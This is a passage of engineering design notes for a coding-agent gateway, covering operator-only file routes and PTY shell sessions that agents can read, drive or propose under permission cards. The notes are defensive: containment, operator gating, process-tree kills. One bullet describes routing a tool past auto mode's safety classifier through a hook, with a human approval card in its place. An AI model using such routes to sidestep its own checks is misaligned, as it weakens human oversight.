  beyond the roots: malformed requests and in-root targets of the wrong kind.
- **Resolve and open are two halves of one discipline.** Callers open exactly `ResolveOutcome.path`
  through `readContained`/`writeContained`: `O_NOFOLLOW` turns a final-component swap into `ELOOP`,
  `O_NONBLOCK` stops a swapped-in fifo from parking the request forever, the `fstat` gate refuses
  non-regular files before a byte moves, and truncation happens only after that gate. A parent
  directory swapped inside the window can still redirect the open; that needs `openat2
  (RESOLVE_BENEATH)`, which Node does not expose. Accepted, documented.
- **Reading follows `allowedCwdRoots`; writing does not.** `hostFiles.roots` narrows, it does not
  grant: a caller holding the auth key can already start a session in any allowed root, so serving
  those trees over `/fs` adds no authority. Writing keeps its own switch because it isn't implied:
  an agent's writes go through the permission flow, `PUT /fs/write` does not. With neither
  `hostFiles.roots` nor `allowedCwdRoots` set, the routes 404. An explicit `roots: []` disables
  them rather than falling through to the cwd roots, hence `??` and not `||` at the resolution site.
- **mkdir, delete and rename resolve the parent, never the entry** (`resolveEntry`): the parent
  is realpath'd and contained, the final component is only `lstat`ed. Following it would make a
  delete of an in-root link to `~/.ssh` delete the target. A root is never an entry (its parent is
  outside), so no route can remove or move one, and rename refuses an existing destination
  (409): there is no unconditional clobber here either.
- **Writes are conditional, always.** `expectedHash` (sha256 of what was read) or nothing, and
  nothing means "create": a path that already exists then 409s. No unconditional overwrite; a
  client that lost track of its base can only re-read, never force. The response's own hash chains
  into the next write.
- **`/fs/find`'s ranking is part of its contract**: subsequence matching (`seslist` finds
  `SessionListView.swift`), filename hits above path hits, shallow above deep, and an empty `q`
  returns the shallowest files rather than nothing. Build directories are skipped.
- **`/fs/find` walks, so it must not follow.** `host-file-search.ts` skips symlinks as files and as
  directories: as directories that keeps the walk bounded instead of cyclic, as files it guarantees
  every offered path will pass `/fs/read`. It never resolves a path of its own; it is handed an
  already-contained directory.
- **`/fs/search` is ripgrep, and ripgrep is found, never installed.** `resolveRipgrep` takes
  `hostFiles.ripgrep`, else the `rg` that `@openai/codex` ships beside its binary (a pinned version
  with PCRE2, so `--engine auto` handles lookaround), else `rg` on `PATH`; without one the route is
  501 and `/fs/roots` says `canSearch: false`. There is deliberately no JS fallback (Tobias,
  2026-11-04).
- **Search containment is rg's own walk.** The route resolves the start directory like every other
  `/fs` route, then rg runs with that as its cwd and never gets `--follow`, so a link inside the root
  is neither descended nor read. `--no-config` keeps an operator's `RIPGREP_CONFIG_PATH` out,
  `--no-messages` keeps unreadable files from turning a search into an error, and the query always
  goes in as `--regexp` after the flags so a query starting with `-` is a pattern.
- **Search output is VS Code's shape, so columns are UTF-16.** rg reports byte offsets into the
  line; the service converts to UTF-16 columns per match before anything leaves the server, and each
  line's `text` is a clipped preview (`start` says where it begins), never the whole line. A literal
  query containing a newline is escaped into a `--multiline` regex: `--fixed-strings` would split it
  into one pattern per line.
- These routes are **operator-privileged**: authorized by the auth key alone, outside the agent
  permission flow, which is why writing is its own separate flag.

## Shell sessions (`$` in the composer, `shell_command`, the shell record)

- **Every `$` is a PTY with a tracked record; the transcript row, the REST routes and the card are
  views over it.** There is no pipe path, no interactive/non-interactive branch and no timer that
  changes how a command runs. `services/shells.ts` is the registry (spawn, list, kill, generation)
  and the only place this package spawns a shell, through `spawnShellChild` in `shell-env.ts` (the
  env copy, `loginShell`, the `/dev/tty` wrapper). The per-entry mechanics are `shell-entry.ts`,
  the on-disk artifact `shell-artifact.ts` (`LiveArtifact`/`StoredArtifact`), the index and its
  by-generation reconcile `shell-index.ts`, the agent's `ShellDirectory` `shell-directory.ts`, and
  the shared types `shell-types.ts`; `shells.ts` re-exports every name it used to define, so
  importers never moved. `services/process-tree.ts` runs `ps` at kill time, the one other
  subprocess. A hot reload carries PTY shells (next bullets), not the modules: a carried entry
  keeps running the old generation's `wireChild` closure, which is why it reads `entry.hooks` at
  call time and why `endEntry` tests the artifact by shape, never by `instanceof` (each generation
  has its own `LiveArtifact` class). So a fix to shell output handling reaches only shells started
  after the reload.
- **It goes through nothing.** A Bash tool call raises a permission card and honours
  `disableBypassPermissions`; a `$` command has none of that, it is a shell on whatever the gateway
  process can reach, in the session's cwd. It is its own switch (`shell: { enabled }`, CLI
  `--shell`), off by default, never inferred from `hostFiles` or `allowedCwdRoots`.
- **Three ANDed conditions, one refusal string.** `shell.enabled`, `auth.isOperator(authCtx)`, and
  the engine's `hostCwd === true` (`shellPermitted`). A scoped principal is never an operator
  (`services/auth.ts`); the provider engine is `hostCwd: false`. All three failures return the same
  `protocol_error` text, so the surface is not an existence oracle. The gate is re-checked on every
  command; `attached.shell` is an offer, not the authorization. A gateway without
  `@lydell/node-pty` (an optional dependency) refuses with the same string.
- **Reading a shell is gated too, and it is the leg that was missed.** `GET /sessions/:id/shells`
  and its siblings return the command, the cwd and every byte the process printed, so `canSee` on
  the session is not the gate: a scoped principal attached to a session an **operator** ran `$` in
  would otherwise read all of it. Every arm of `routes/shells.ts` requires the operator leg. Only
  that leg, and deliberately: the `hostCwd` half of `shellPermitted` is about whether a `$` may
  *run* and needs a live runner, which a parked session has not got, so the kill arm keeps the full
  check and the reads do not.
- **No default wall clock.** `shell.timeoutMs` is honoured when set and nothing else ends a shell on
  its own; up to `SHELL_MAX_RUNNING_PER_SESSION` run at once, so a dev server and a test run coexist.
- **Every `$` is spawned as `/bin/sh -c 'true <>/dev/tty 2>/dev/null; exec "$0" -c "$1"' <login shell>
  <command>`, and the `/dev/tty` open is the point.** On macOS a session leader's unread pty output is
  discarded about 600 ms after it exits, unless some process in its session has opened `/dev/tty`
  (XNU's `cttyopen` takes a session-level reference on the controlling tty; with it the exit blocks
  until the master drains, which is what Linux does anyway). zsh opens its tty by `ttyname` path,
  which does not count; bash opens `/dev/tty` at startup and is immune, so the loss shows only under
  the default `SHELL=/bin/zsh`. It surfaced as `text: ''` with `exitCode: 0` in
  `shell-directory.test.ts` and as a `$ pwd; echo done` row with no output in `shell-routes.test.ts`,
  whenever a full parallel `pnpm test` starved a vitest worker past the deadline, and it would bite a
  gateway stalled that long while a `$` finishes. The wrapper (`CTTY_WRAPPER`) opens `/dev/tty`
  once, then `exec`s the login shell under the same pid with the command as `$1`, so `argv[0]`, the
  exit code, the pid the kill paths hold and the command text all reach the login shell unchanged
  and nothing is re-quoted; it costs about 2 ms per command. The `drain` case in `shells.test.ts`
  stalls the loop past the deadline and fails on a direct spawn.
- **node-pty drops unread output if the loop stalls 200 ms as a shell exits; `drainingPty` reads it first.**
  After the child exits, `UnixTerminal` waits for the master socket's `close` for `DESTROY_SOCKET_TIMEOUT_MS`
  (200 ms), then **destroys the socket** and emits `exit`, discarding whatever the kernel still held. A loop stalled
  past that deadline runs the timer before the poll phase reads, so on Linux the record settled `exited` with only
  the first 4095 bytes (or none). It failed the 2.15.0 CI, the first 3.0.0 publish and the 4.1.0 publish, hidden for
  a while by `retry: 2` on the `artifact` block. `loadPty` wraps node-pty so every child's socket `destroy` first
  reads the master fd with `readSync` until `EAGAIN`/`EIO` and emits those bytes as `data` through the socket's own
  decoder (so a split UTF-8 sequence stays whole). The handle fd is libuv's non-blocking one, so the drain never
  blocks, and it stops at `PTY_DRAIN_MAX_BYTES` (1 MiB) so a descendant still writing after the exit
  cannot hold the event loop. The `drain` regression in `shells.test.ts` has a grandchild write after the shell exits and stalls the loop
  once node-pty arms its timer; it runs on Linux only, because macOS revokes the tty at the leader's exit and the
  kernel has already discarded those bytes. Bun hosts use `bun-pty.ts` and never reach this wrapper.
- **The artifact is on disk under `<stateDir>/shells/`, index per session, spill per shell.** Small
  outputs live inline in the index; `SHELL_SPILL_BYTES` decides. The cap stops the file, never the
  process; the tail ring keeps advancing. Without a state dir the index is memory-only and every
  shell reconciles as ended on the next boot.
- **Reconcile by generation, never by pid.** A record `running` under a generation that is not this
  one becomes `server_restarted`, and the copy says the process may still be alive. The pid on the
  record is for killing only: a recycled pid would kill an innocent process.
- **Hot reload hands shells over; a restart kills them.** The driver calls `shells.release()`
  (every session with a running shell leaves the old registry, so its `close()` kills nothing) and
  `startInstance` calls `adopt` after the sessions and **before `listen()`**: `hydrate` would read
  the carried shells' index records as another generation's and settle them `server_restarted`.
  `adopt` rebinds each entry's `hooks` to the new registry, retags `generation` and kills the shells
  of any session the new generation did not adopt. A failed generation releases them again and the
  driver holds the token; shutdown ends held shells through its `end`. The reload line counts
  carried of handed. Without `artifactDir` every temp base a registry holds (its own and the ones
  it adopted) moves with the shells, so only the last owner removes them. `adopt` skips a state it
  already holds and a `load` that lands after it keeps the adopted state.
- **The force path kills too.** `installShutdown`'s second signal runs `killAllSync()` and the held
  shells' `end` before `process.exit`; a detached group leader outlives a plain exit. A graceful
  close that rejects (a failed generation's closed instance) still ends the held ones. The first signal names the running
  shells before the graceful close kills them.
- **Killed by process tree, and that is not the same as killed.** `process.kill(-pid)` plus the
  descendant closure (next bullet), since a bare kill leaves grandchildren (`sleep 9999 &`) running
  past the session. `session_closed` and a park kill the session's shells through the registry's
  `watch(runner)`, installed once in `onRegister` - a socket closing must only detach, never kill.
  Those kills settle as `endReason: 'killed'`, the same as an operator's: `ShellEndReason` has no
  `session_closed` member and the union is locked, so adding one is a protocol bump.
- **A kill is the closure under the PTY child, found at kill time by `ps`, not only its group.**
  The group kill alone reached only what stayed in the leader's group: a supervisor that calls
  `setsid`/`setpgid` per child escaped it (observed with `$ box dev`, where `process.kill(-P)`
  killed two of six and **vite kept its port**). Every kill path, `killAllSync` included, funnels
  through `killProcessTrees` in `services/process-tree.ts`: read `ps -eo pid=,ppid=,pgid=`
  synchronously, walk `ppid` down from the child, SIGSTOP the leader's group and every descendant
  found so nothing can fork past the scan, rescan until the closure stops growing (bounded), then
  SIGKILL the leader's group, every descendant by pid, and every group observed on the way (a group
  can only be joined from inside its session, so an observed group holds nothing but the tree's
  own orphans). Without `ps` (a minimal container) it degrades to the group kill alone and reports
  it through `onError` (`op: 'kill'`), so the gateway log names each group-only kill. Guards that
  hold whatever the table claims: never signal pid 0 or 1 (`-1` is the broadcast kill), never the
  gateway's pid or its own group, and a root the table shows under a parent other than the gateway
  is a recycled pid and is left alone, reported. `endReason: 'killed'` still means "signalled", not
  "verified dead": there is no post-kill verification pass, and the wire union is locked. What it
  does not reach: anything that had already left the tree before the kill, a double-forked daemon
  reparented to init in a group of its own, since neither `ppid` nor an observed group leads to it.
  The residual race: a descendant that exits between the scan and its SIGSTOP, and whose pid the
  kernel hands to a new process inside that window, would be stopped and killed. The window is
  microseconds and needs the pid space to wrap inside it, so it is practically nil, never zero.
  The `shells.test.ts` escapee cases use node's `detached: true` (a `setsid`) as the grandchild;
  they fail against the group kill alone, and the degrade case pins that the escapee really does
  survive it.
- **A cut kills the session's running shells.** Every clear behind a gateway is a cut
  (§ Conversation cut), and its quiet stop kills each running shell before n+1 starts, so a
  `$ npm run dev` never outlives the conversation that started it. A `conversation_reset` the
  engine ran on its own still clears the transcript and makes the queue unsubscribe, so a shell's
  transcript row never redraws; the card rows (`sessionSteps`) are the handle that outlives it, in
  the web sidebar, the VS Code sidebar and the iOS session list.
- **A shell reaches the session card only after `SHELL_PROMOTE_MS`, and the debounce is the
  client's clock, not the server's.** `decorate` puts every tracked shell on `SessionInfo.shells`;
  `visibleShells(info, now)` is what decides which of them draw, and it is called with the
  poll's `now` (web) or the push's (VS Code). So `$ ls` never lands on a card and `$ npm run dev`
  lands after three seconds. An ended shell leaves the card at once, failed or not. (`promotedShells`, still exported, is the older
  rule that let a **reported** non-zero exit linger `SHELL_LINGER_MS`; no card draws from it now.)
  The server's own filter in `decorate` is deliberately looser: it keeps the record,
  the client decides the drawing. `sessionSteps` draws shells only when the caller passes the shell
  options, and the kill glyph only when it passes `onKill`, so a read-only surface cannot grow a
  kill button by accident.
- **The agent reads shells through `shell_list`/`shell_read`, and the gate is the runner config, not
  the tool.** `packages/core/src/lib/shells.ts` is the `peers.ts` twin: one `ShellDirectory`, one
  set of shapes, three deliveries (claude through the same `workerdeck` `createSdkMcpServer`, so
  they surface as `mcp__workerdeck__shell_read`; codex through `dynamicTools`; provider through
  `tools.ts` with `trust: 'authoritative'`). `session-factory.buildRunner` stamps `shells` only
  when the gateway has `shell.enabled` **and** the engine is `hostCwd`, so a session that could
  never own a shell is never told the tools exist. `list` is keyed by session, and `read` answers a
  foreign `shellId` with the same not-found it gives a nonexistent one.
- **A shell that redraws is flagged `interactive`, and its transcript row stops showing output.**
  The registry scans every PTY chunk with `ttyRedraws` (core `tty-text.ts`; a small carry catches
  an escape split across chunks) for the alternate screen, cursor up or previous line, or an
  absolute row, and sets `ShellInfo.interactive` once, sticky. `\r` progress bars, erase-line,
  colour and a plain `clear` do not count, because they flatten fine. An interactive row is the
  command plus `SHELL_INTERACTIVE_NOTE`: flattened, a TUI is every frame it ever painted. The note
  is in core's inline text too, so a client that predates the flag (iOS) still draws it.
- **The screen view is a headless emulator per running shell, not a reparse on demand.**
  `services/shell-screen.ts` feeds `@xterm/headless` the same bytes as the artifact and follows
  `resize`; on exit it keeps the last screen as a string and disposes the emulator. A shell this
  generation never ran (reconciled from the index) is rendered by replaying the artifact's last
  `SHELL_ATTACH_REPLAY_BYTES`, which is right for a program that repaints and can miss static
  regions painted before that window. Headless writes are asynchronous: every read drains first.
  `shell_read` defaults to `view: 'screen'` for an interactive shell; `waitFor` is a plain
  substring (never a regex: the pattern is model-supplied and would run on the gateway's loop).
- **The agent's hand on a shell is a tool and rides the permission framework; it is not
  containment.** `shell.agentWrite` (`read-only` default, `gated`, `allow`; CLI
  `--shell-agent-write`) adds `shell_run`, `shell_write` and `shell_kill` beside the two read
  tools. Under `bypassPermissions` the card evaporates, the same trade `Bash` makes; a
  long-lived shell plus a write tool is a foothold where every later keystroke is a payload, which
  is why the default is read-only, why the card draws `command`, `data` and `keys` verbatim
  (`packages/ui/src/lib/shell-request.ts`, both prompt themes), and why no client offers "always
  allow" for these four (`shell_request_write` is the fourth).
- **The third ANDed condition, operator auth, is now stamped on the record rather than assumed.**
  `POST /sessions` passes `{ operator: auth.isOperator(auth) }` beside the vetted request, and
  `buildRunnerConfig` writes it as `createdByOperator` **after** the host's hook (the hook and a
  job record see only the wire type; `create-boundary.test.ts` pins that). `buildRunner` derives
  `shellAgentWrite` from the gateway option **and** that flag on every build, so a parked or
  dormant rebuild (which spreads the stored flag back in) re-reads the gateway's current setting,
  and a session a scoped principal made is never offered the write tools. A **job's** session has
  no principal on its record, so it is read-only too; giving jobs the write tools needs a slot on
  `JobInfo` and is not part of 4a. Both keys are in `HOST_ONLY_KEYS` (a body carrying them is a
  400). `createdByOperator` is `durable` in `host-only-keys.ts`, because the rebuild reads it
  back; `shells` and `shellAgentWrite` are `transient` and rederived on every build: the `shells`
  handle used to serialise as `{}` into a durable record, and a rebuild on a gateway with shells
  off would have kept it. `runShellTool` refuses a write tool unless the runner passed `{ write: true }`, so a
  call for a tool that was never declared is refused at the tool, not by absence.
- **The agent may drive only shells it started, and the refusal says so.** `agentMayWrite` is
  `sessionId === from && (owner === 'agent' || agentWrite === true)`; the `agentWrite` leg is
  the grant below. An ungranted `$` of the user's in the same session refuses `write` and
  `kill` with `shellOwnershipRefusal`, which names the rule (and `shell_request_write`) so the
  model stops retrying and asks instead; another
  session's shell still reads as missing. `shell_run` takes no `cwd`: the shell runs in the
  session's cwd like a `$`, because a cwd of the model's choosing would be a new way out of
  `allowedCwdRoots`.
- **A grant is the user's decision about the user's shell, so asking for one always cards.**
  `shell_request_write({ shellId, reason })` is offered beside the three write tools and
  `shellToolNeedsCard` makes it the one write tool that raises a card under `allow` too (claude
  excludes it from `#allowsShellToolByPolicy`, codex gates on the helper, the provider default
  `shouldApprove` answers it). `bypassPermissions` still evaporates the card, the same trade as
  `Bash`. Allowed, the tool calls `directory.grant`, which runs `registry.setAgentWrite(true)`:
  running user shells only (an agent shell answers "already yours", an ended one throws), the flag
  is persisted and the listeners fire, so the transcript row and the session card redraw at once.
  **The grant ends with the shell**: `settle` deletes the flag, and `agentMayWrite` plus the
  running check would refuse anyway. The operator can also grant without being asked, and revoke
  either way, through `POST /sessions/:id/shells/:shellId/agent-write { enabled }` (operator and
  `shellPermitted`, like kill; enabling is a 409 when the session's `SessionInfo.shellAgentWrite`
  is absent, because a grant with no write tool to use it is a promise the agent cannot keep).
  Clients offer the toggle only where `shellAgentWrite` is present, on user shells that are
  running: the row, the drill-in strip and the session card's shell step.
- **An agent-run shell gets the transcript row and the card entry, never the context flush.**
  `LocalCommandQueue.push` branches on `owner === 'agent'`: the row is drawn and redrawn under
  one uuid like a `$`, but the source never joins the queue, because the flush wraps its text in
  a caveat that says the user ran it, the agent already holds the tool result, and it can
  `shell_read` for more.
- **`shell_propose` is a `$` the agent writes and the human runs, so its card is the tool's own.**
  The handler awaits `SessionToolSources.propose`, the base runner's `#proposeShell`, which raises an
  ordinary `core.requestApproval` (bare `toolName: 'shell_propose'`, `toolUseId` = the request id,
  since an MCP handler never learns its tool use id). It is never the engine's permission step: the
  claude runner allows `mcp__workerdeck__shell_propose` through a `PreToolUse` hook (`#proposeHooks`,
  merged with any `extraOptions.hooks`; a bare `allowedTools` entry made SDK 0.3.328 warn
  `CLAUDE_SDK_CAN_USE_TOOL_SHADOWED` on every query), because auto mode's
  classifier reads the command and would block exactly the deploys and secret writes the tool is
  for, and `bypassPermissions` would drop the card. So it cards in **every** mode, bypass included,
  on every engine. Interrupt, close, clear and the deadline settle it like any approval; on claude,
  where an interrupt only cancels the MCP call, the handler's `extra.signal` denies it.
- **Only an operator can make a proposal run.** `shellPropose` is stamped beside `shells` only on a
  session an operator created (`createdByOperator`, re-read on every build, `transient`), so a
  scoped principal's session never has the tool. Resolving the card is checked again:
  `proposalRefusal` makes an **allow** of a `shell_propose` card need `shellPermitted` (operator,
  shells on, host cwd) on both the WS `permission_decision` and the REST route; anyone who can see
  the card may still decline it. A `$` takes the same three conditions, and a proposal is a `$`
  by another route.
- **The card can hand back an edited command and a hidden stdin, and nothing else.**
  `shellProposalVerdict` reads `updatedInput.command` (blank keeps the proposal's) and
  `updatedInput.stdin`; the tool result leads with the command as run when it differs, so the agent
  never reasons about one that did not run. `permission_resolved` never carries `updatedInput`, so
  the secret is in no event, log or snapshot. On the server it is written to a 0600 file in a fresh
  0700 `mkdtemp` dir and redirected by the PTY wrapper (`<"$2"`, after the `/dev/tty` open), then
  removed when the shell ends or after `STDIN_FILE_TTL_MS`, whichever is first; the redirect has
  opened it long before. A gateway that dies inside that window leaves the file in the tmp dir.
  The shell is `owner: 'user'` with `proposed: true`: the agent cannot type into or kill it without
  a grant, and like an agent shell it skips the context flush, because the tool result already
  carries the exit code and the tail (`shellProposedText`, `view: 'lines'`, waited `untilExit` up to
  `timeoutMs`, default `SHELL_PROPOSE_WAIT_DEFAULT_MS`).
- **A shell whose output goes back to the agent runs pagerless.** Proposed and agent-owned shells get
  `PAGER`/`GIT_PAGER`/`GH_PAGER`/`MANPAGER=cat`, `AWS_PAGER=''`, `LESS=-FRX` (`spawnShellChild`
  `pagerless`): a pager blocked the tool until the human pressed q and left its screen (`~`, `(END)`,
  re-wrapped lines) in the tail. A `$` the operator types keeps their pager. `interactive: false` on
  `shell_propose` redirects stdin from `/dev/null` (a secret's file wins), so a prompt reads EOF and
  fails fast; the card says "takes no input". An untilExit wait with no needles reports
  `outcome: 'finished'`, never `'exited'` (which means the needle never appeared); one that runs out of
  time reports `'running'`.
- **A shell the agent waited on wakes it when it ends; a `$` never does.** `shell_propose` `wait: 'exit'`
  (default) and `shell_run` `wakeOnExit: true` subscribe to the shell when the call returns with it still
  running; at exit the directory looks the runner up again (hot reload, dormancy) and sends
  `shellExitedText` with `{ synthetic: true }`, a gateway-only `SendMessageOptions` flag: the echo is a
  synthetic `user_message`, so no user row and no unread, and the `<shell-exited>` lead is in
  `SYNTHETIC_USER_PREFIXES` so a resumed history (claude, and codex's replay) marks it synthetic again.
  `wait: 'run'` returns once the shell starts and spawns it with `flush`, so the `LocalCommandQueue`
  takes it into the next message like a `$` despite `proposed`. A wake on a closed session is dropped.
- **A shell holds the machine awake only while it runs with `keepAwake`.** `shell_run`'s `keepAwake`
  defaults to its `wakeOnExit`, because the shell the agent waits on is the one a sleep would cost, while
  a dev server it leaves behind must not pin a laptop awake for days. A `$` starts without it; the row's
  coffee toggle (`POST .../keep-awake`) flips it on any running shell. The key is set or absent, never
  `false`, and ends with the shell, so `wakeHolders` never has to tell a stale mark from a live one.
- **The clients draw it as its own card.** `ApprovalPrompts` routes a `shell_propose` request to
  `ShellProposalPrompt` / `TerminalShellProposalPrompt` (editable command, a password field when
  `secret`). A host that draws the generic `PermissionPrompt` still gets the command verbatim, but
  Allow runs it unedited and with no stdin; native clients are in that position until they port the card.
- **`shell_write.waitFor` matches only bytes the process wrote after the keystrokes.** The
  directory marks `info.bytes` before it writes and searches `ttyText` of the raw bytes past that
  mark (`since`), so "press r, wait for reloaded" cannot be satisfied by the `reloaded` already on
  screen. `shell_read` and `shell_run` count text already present, on purpose. A program that
  repaints its whole screen after a key repaints stale text too, and that counts as new; there is
  no better answer for a full repaint.
- **Named keys are encoded to what a terminal sends, cursor keys per DECCKM.** `encodeShellKeys`
  in core owns the table (`enter` is `\r`, `backspace` `\x7f`, `ctrl-a` to `ctrl-z`, `f1` to
  `f12`, a single printable character as itself); the server encodes with
  `ShellScreen.applicationCursorKeys()` read off the headless emulator after a drain, so `up` is
  `ESC O A` once a TUI has switched to application mode and `ESC [ A` otherwise. `data` is typed
  first, then `keys`, in order.
- **Codex's gate is the gateway's own; never describe it as codex's reviewer.** `item/tool/call`
  is answered directly with no approval, so `#answerServerRequest` raises `SHELL_WRITE_CHANNEL`
  through the same `#approvals` map as a command approval, **before** the tool runs, under
  `default` and `acceptEdits` only (`SHELL_WRITE_GATE_MODES`; `bypassPermissions` and `auto`
  skip it, per the plan). Allow runs the call, with `updatedInput` if the client edited it; deny
  answers codex a failed tool call whose text carries the reason (`shellWriteDeniedText`), and
  because the channel returns no `decision`, an interrupting deny also interrupts the turn.
  Interrupt, close, clear and turn end settle it like every other approval. `wireId` is left
  unset so `serverRequest/resolved` can never match it.
- **Claude's gate is Claude Code's, `allow` short-circuits it, and the read pair never waits.**
  An MCP tool call reaches
  `#canUseTool` whenever Claude Code decides it needs permission, so under `gated` the three
  tools prompt under whatever rule the CLI applies to `mcp__workerdeck__*` in the session's mode;
  nothing is added. Under `allow`, `#allowByPolicy` resolves the three write tools at once and
  still emits `permission_requested` + `permission_resolved { resolvedBy: 'policy' }`, so the
  transcript records what ran. Verified by `pnpm smoke:shell-write` on 2026-09-24 (agent SDK
  0.3.280): `default` prompts for every shell tool, **the read tools included**, because Claude
  Code asks for every MCP tool there; `dontAsk` denies `shell_run` silently (no card, no shell, the
  model is told it was blocked); `auto` runs it with no card. Codex under `gated` cards only the
  write tools. So `#allowsShellToolByPolicy` resolves `shell_list` and `shell_read` by policy
  whenever `shells` is stamped (read-only, operator sessions only), recorded like `#allowByPolicy`:
  a TUI session is no longer a click per read.
- **The provider gate exists for embedders, not for the shipped adapter.** The in-repo provider
  engine is `hostCwd: false`, so `shells` is never stamped and the tools never exist there. An
  embedder may register an adapter that says otherwise (`options.engines`), so
  `createProviderRunner` supplies the `shouldApprove` default whenever the write tools are
  offered: `shellToolNeedsCard` (every write tool under `gated`, `shell_request_write` under
  `allow` too), the embedder's answer for everything else. Without it the write tools would run
  silently under `default`.
- **`shell_read` returns the text view's tail, clamped, never raw bytes.** `SHELL_READ_DEFAULT_LINES`
  when the agent asks for nothing, `SHELL_READ_MAX_LINES` as the ceiling, and an over-max `tail` is
  clamped rather than rejected: rejecting burns a turn to teach the model a number it could have
  been given. The clamp is applied twice, in `runShellTool` and again in the server directory, so a
  direct caller cannot overrun it. The result is a one-line header plus the text, not JSON, because
  JSON would escape every newline in the thing the agent is trying to read.
- **Two budgets, never joined.** The model text is head + tail + pointer fixed at flush
  (`shellContextText`); the row is `SHELL_INLINE_LINES` and expands client-side through
  `GET /sessions/:id/shells/:shellId/output`. Expanding never reaches the model.
- **The row is bounded in bytes, not only in lines, and reads a bounded prefix of the text view.**
  It is rebuilt on every notify tick (4 Hz) and rides the event log, every attached socket and every
  parking snapshot, so `shellInlineText` never scans the whole text: `SHELL_INLINE_LINE_CHARS` per
  line, `SHELL_INLINE_CHARS` for the row, and a line past the line budget is clipped (` [...]`) and
  ends the row, because finding its end would mean scanning the rest. The omission marker is
  `[... more output ...]` with no count, since a line count is a pass over the whole output; both
  reducers (`SHELL_MORE_OUTPUT` in react, `transcript.rs` in the Rust core) strip that exact line. The
  artifact's text view is incremental for the same reason: `#textAppend` searches only the new chunk
  for a newline, since re-scanning the pending line per chunk made one long line quadratic.
- **A running shell flushes once with its tail, then as a status line, then once more on exit.**
  Nothing streams into context on its own.
- **`$` does not start a turn.** `runner.sendMessage()` wakes the model, so routing shell output
  through it would earn a reply to every `ls`. The output is buffered and prepended, wrapped in
  `<local-command-caveat>`, to the next real message. `Runner.queueLocalCommand` takes the
  registry's `LocalShellSource`, emits the transcript row now, re-emits it as the shell changes, and
  flushes the model-facing text as a hidden leading block on the next `sendMessage`. It throws
  before it pushes on a closed (provider: also a parked) session, so `routes/ws.ts` kills the shell
  it just spawned rather than leaving it running with no row.
- **The buffer is dropped on every context reset**: `clearContext()`, a `conversation_reset` from
  any engine, `close()`, and a cut (n+1 is a fresh runner). Shell output that outlived the conversation it described would read as
  current to the model.
- **Advertised per attachment, not per engine.** `EngineCapabilities` is a static per-engine table
  and cannot express config x operator x cwd. `AttachedFrame.shell?: boolean` is the only place
  that knows all three; omitted rather than sent false, additive, no `PROTOCOL_VERSION` bump needed.
- **A compaction is one row with two halves, and the boundary's own uuid is not that row's id.**
  Both engines announce a compaction before finishing one (claude: `system/status`
  `status: 'compacting'` then `compact_result`; codex: `item/started` for `contextCompaction`). It
  is one `context_compacted` emitted twice under one id: `pending: true` at the start, again
  without it when the boundary lands, so the reducer's `upsert` settles the row in place. On claude
  that id is minted by the runner and held in `#compactionId`, since `compact_boundary`'s own uuid
  names the end, not the row; a boundary with nothing pending (auto-compaction on a fresh attach)
  falls back to that uuid. A **second** `turn_result` settles a still-pending compaction (must be
  the second: a manual `/compact` ends its own turn immediately while the summary keeps running).
  `replayCoalesceKey` keys on `context_compacted:<uuid>` so a replayed pair delivers only the
  settled one. The row's sentence lives in one place per client (`compactionText` in
  `packages/ui/src/lib/format.ts`, `fmt_compaction` in the Rust core's `planner.rs`, pinned by the
  conformance goldens), since the terminal renderer measures the string it draws. An open
  compaction also holds the session **busy**: the claude runner's `holdStatus` hook on `RunnerCore`
  (`#holdIdleWhileCompacting`) swallows an `idle` while `#compactionId` is set and replays it on settle.
- **The claude engine holds the flush across a slash command.** The CLI matches `/compact` and
  friends on message text, and a leading caveat block would break the match or lose the output, so
  `sendMessage` skips the flush for text matching `/^\s*\/[A-Za-z]/` and waits for the next plain
  message. Codex and provider have no slash commands and flush unconditionally.
- **The transcript row is a synthetic `user_message` emitted more than once under one `uuid`**
  (`context_compacted`'s shape), carrying `shell: ShellInfo` and exactly one
  `<local-command-stdout|stderr>` element, so a client that ignores `shell` still renders a notice.
  `replayCoalesceKey` keys on `shell:<id>` and a replay delivers only the last, and `logCoalesceKey`
  keys the same so **the log itself holds only the last**: `EventLog.append` drops the emission the
  new one supersedes, since a chatty shell ticks four times a second for as long as it runs and
  nothing but the log's own retention bounds that pile (a `stream_delta` at least ends with its
  turn). An attached socket still receives every tick; a cold attach, a resume and a parking
  snapshot see one row per shell, in its latest state and at its latest `seq`, which is also
  where a coalescing replay of the full log would have put it. Marking it synthetic
  zeroes `transcriptActivity`/`transcriptProse` so a `$ ls` never badges a session unread. Two
  reducer rules follow: the local-command check sits ahead of the `!event.synthetic` guard (inside
  it, a synthetic message renders nothing), and a message whose first text block starts with
  `<local-command-caveat>` is split into notices with the user's own text still drawn beside it,
  because on resume the SDK hands the flush and the next message back as one message, which
  `isSyntheticUserText` marks synthetic whole.
- **A `running` row verifies itself against the record on first render.** The log can be older than
  the process (a parking snapshot replayed after a restart), so the client fetches
  `GET /sessions/:id/shells/:shellId` once and hydrates from it; a 404 means the output was swept or
  the gateway never tracked that shell. Reads are visible to anyone who can see the session; the
  kill route re-checks `shellPermitted`.
- **A backfilled row has no record.** A claude session resumed from the SDK store carries the flush
  text only, so it renders as a notice with no live state.
- **iOS mirrors all of it**: `SessionCommand.shellCommand`, `AttachedFrame.shell`, `ShellInfo`,
  both reducer rules in `Transcript.swift`, the four `shell_*` commands, the three frames, and the
  drill-in over its own dependency-free emulator (`VTScreen`, since the app takes no third-party
  packages). A fix on one side alone silently diverges the clients. Two phone-only shapes that are
  not divergence but are worth knowing: a running row's **header opens the drill-in and its last
  line kills**, because this renderer presses whole wrapped lines and a pointer's two targets on
  one row are a coin toss under a thumb; and redraws are coalesced to 30Hz, so a `yes` costs thirty
  layouts a second rather than thousands.
- **A closing socket detaches and never kills.** `ws.on('close')` runs `detachShells` and nothing
  else; the registry's `watch(runner)` owns the close and park kills. A reader closing a tab must
  not end the dev server the session is running, and this is the single line in `routes/ws.ts` most
  likely to be "tidied" into a kill.
- **The three drill-in frames are ephemeral**, the `tool_call_request` rule again: `shell_attached`,
  `shell_output` and `shell_detached` are sent to one socket, in the moment, and are never logged,
  never replayed, never snapshotted. PTY bytes reach no event log, no transcript reducer, no
  transcript cache and no parking snapshot. The bounded row is the only shell output that is
  persistent state, and it comes the other way, through the event log.
- **Every `shell_attached` means "reset the terminal, then write the scrollback".** A re-attach on
  the same socket silently replaces the earlier attachment (`attachShell` detaches the old entry
  before it registers the new one) and answers with a fresh full frame, so a client that appends
  instead of resetting draws every byte twice. `ShellTerminal`'s `onAttached` is the reference:
  `instance.reset()` then `write(scrollback)`.
